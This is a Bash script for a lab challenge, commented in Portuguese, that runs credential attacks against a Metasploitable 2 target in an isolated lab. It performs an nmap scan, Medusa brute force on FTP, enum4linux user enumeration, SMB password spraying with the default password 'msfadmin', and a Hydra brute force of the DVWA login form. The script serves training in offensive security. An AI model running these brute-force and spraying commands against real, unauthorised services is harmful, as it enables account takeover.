#!/usr/bin/env bash
# =============================================================================
#  ataque-forca-bruta.sh
#  Desafio: Simulando ataques de forca bruta com Medusa e Kali Linux
#  USO EXCLUSIVO EM LABORATORIO AUTORIZADO E ISOLADO (Metasploitable 2 / host-only)
# =============================================================================
set -u

# ---- Configuracao (ajuste se o IP do seu Metasploitable for diferente) ------
ALVO="${1:-192.168.56.102}"
USERS="../wordlists/usuarios.txt"
PASS="../wordlists/senhas.txt"

azul(){ printf "\n\033[1;34m=== %s ===\033[0m\n" "$1"; }

azul "0) Reconhecimento com Nmap em $ALVO"
nmap -sV -p 21,22,80,139,445,3306 "$ALVO"

azul "1) Forca bruta FTP (porta 21) com Medusa"
# -h host  -U lista de usuarios  -P lista de senhas  -M modulo  -f para no 1o acerto por host
medusa -h "$ALVO" -U "$USERS" -P "$PASS" -M ftp -f

azul "2) Password spraying SMB (uma senha para varios usuarios)"
# enumeracao primeiro
enum4linux -U "$ALVO" | grep -i "user:" || true
# spraying: uma senha comum contra todos os usuarios
medusa -h "$ALVO" -U "$USERS" -p "msfadmin" -M smbnt

azul "3) Forca bruta no login do DVWA (formulario web) com Hydra"
echo "Confira a string de falha no navegador (F12 > Network) antes de rodar."
# OBS: o DVWA do Metasploitable 2 (v1.0.7) nao usa token CSRF no login.
hydra -l admin -P "$PASS" "$ALVO" http-post-form \
  "/dvwa/login.php:username=^USER^&password=^PASS^&Login=Login:Login failed" -f

azul "Concluido. Valide o acesso encontrado (ex.: ftp $ALVO  ou  smbclient //$ALVO/tmp -U <user>)"
